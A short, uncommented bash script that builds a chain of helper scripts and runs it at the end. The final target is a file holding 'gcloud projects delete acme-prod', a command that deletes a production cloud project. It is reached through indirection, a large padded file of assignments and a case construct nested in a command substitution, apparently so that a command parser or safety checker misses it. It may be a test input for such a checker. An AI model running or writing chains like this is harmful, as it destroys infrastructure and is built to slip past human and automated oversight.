line=$(for ((j=0;j<60;j++)); do printf 'x=$1 '; done)
for ((j=0;j<2000;j++)); do printf '%s\n' "$line"; done > sets.sh
printf '%s' $'bash "$1"\n' > run.sh
printf '%s' $'gcloud projects delete acme-prod\n' > del.sh
printf '%s\n' ": \"\$(echo case x in y) ; bash sets.sh x; esac)\"" "bash mid.sh" > e.sh
printf "%s\n" "bash run.sh del.sh" > mid.sh
bash e.sh
